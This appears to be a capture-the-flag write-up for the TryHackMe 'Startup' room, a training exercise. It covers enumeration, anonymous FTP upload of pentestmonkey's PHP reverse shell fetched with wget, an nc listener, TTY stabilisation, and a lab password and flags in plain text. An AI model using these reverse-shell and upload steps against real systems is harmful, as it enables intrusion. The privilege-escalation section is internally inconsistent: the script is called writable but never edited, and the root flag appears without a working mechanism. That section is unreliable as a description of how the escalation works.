# Startup

## Initial Enumeration

Added the target IP to `/etc/hosts` with the hostname:

```text
lol.lol
```

### Nmap Scan

```bash
nmap -sC -sV 10.48.130.169 -oN nmap.txt
```

Open ports:

| Port | Service | Version |
|------|----------|----------|
| 21 | FTP | vsftpd 3.0.3 |
| 22 | SSH | OpenSSH 7.2p2 |
| 80 | HTTP | Apache 2.4.18 |

### Important Finding

The `ftp-anon` NSE script revealed:

```text
Anonymous FTP login allowed
```

Files available:

- important.jpg
- notice.txt

---

## Web Enumeration

Checked the website source code using `Ctrl + U`, but found nothing interesting.

### FTP Login

```bash
ftp 10.48.130.169
```

Credentials:

```text
Username: anonymous
Password: anything
```

Downloaded files:

```bash
mget important.jpg notice.txt
```

### Findings

- `important.jpg` was an Among Us meme.
- `notice.txt` contained a warning about users uploading memes.
- The note mentioned that **Maya is looking pretty sus**, which appeared to be a possible username.

Hidden file discovered:

```text
.test.log
```

but it was not useful.

---

## Directory Enumeration

### Gobuster

```bash
gobuster dir -u http://lol.lol -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt | tee gobuster.txt
```

Discovered:

```text
/files
```

The directory contained the same files found through FTP.

---

## Initial Access

Anonymous FTP uploads were allowed, so I uploaded a PHP reverse shell.

### Reverse Shell

Downloaded from:

```text
https://github.com/pentestmonkey/php-reverse-shell
```

```bash
wget https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php
```

Renamed:

```bash
mv php-reverse-shell.php index.php
```

Uploaded it into the writable FTP directory.

### Listener

```bash
nc -lvnp 54321
```

After opening the uploaded PHP file in the browser, the shell connected back.

Result:

```text
uid=33(www-data) gid=33(www-data)
```

Current user:

```text
www-data
```

---

## Shell Stabilization

Spawned a proper TTY:

```bash
python -c "import pty; pty.spawn('/bin/bash')"
```

Backgrounded it:

```text
Ctrl + Z
```

On the attack box:

```bash
stty raw -echo && fg
```

Pressed Enter twice and obtained a stable shell.

---

## User Enumeration

Discovered a user named:

```text
Lennie
```

### recipe.txt

Found:

```text
Someone asked what our main ingredient to our spice soup is today. I figured I can't keep it a secret forever and told him it was love.
```

Answer:

```text
love
```

---

## Investigating suspicious.pcapng

Found:

```text
incidents/suspicious.pcapng
```

Hosted it:

```bash
python -m SimpleHTTPServer 8000
```

Downloaded it locally:

```bash
wget http://lol.lol:8000/suspicious.pcapng
```

Opened with:

```bash
wireshark -r suspicious.pcapng
```

After following TCP streams, I found the password:

```text
c4ntg3t3n0ughsp1c3
```

---

## Switching to Lennie

```bash
su Lennie
```

Password:

```text
c4ntg3t3n0ughsp1c3
```

Login succeeded.

### User Flag

```text
THM{03ce3d619b80ccbfb3b7fc81e46c0e79}
```

---

## Privilege Escalation

Inside Lennie's home directory, there was a scripts folder containing:

```text
planner.sh
startup_list.txt
```

### planner.sh

```bash
#!/bin/bash
echo $LIST > /home/lennie/scripts/startup_list.txt
/etc/print.sh
```

### /etc/print.sh

```bash
#!/bin/bash
echo "Done!"
```

Permissions:

```text
-rwx------ 1 lennie lennie 25 Nov 12 2020 /etc/print.sh
```

Since the file was writable, I investigated further.

### Timestamp Observation

Current time:

```bash
date
```

```text
Thu Jun 18 13:17:44 UTC 2026
```

`startup_list.txt` showed matching updates:

```text
-rw-r--r-- 1 root root 1 Jun 18 13:17 startup_list.txt
```

This indicated a root-owned cron job was executing the script periodically.

### Monitoring

```bash
watch ls -l startup_list.txt
```

The timestamp kept changing, confirming execution.

Reading the file:

```bash
cat startup_list.txt
```

Result:

```text
THM{f963aaa6a430f210222158ae15c3d76d}
```

---

## Root Flag

```text
THM{f963aaa6a430f210222158ae15c3d76d}
```
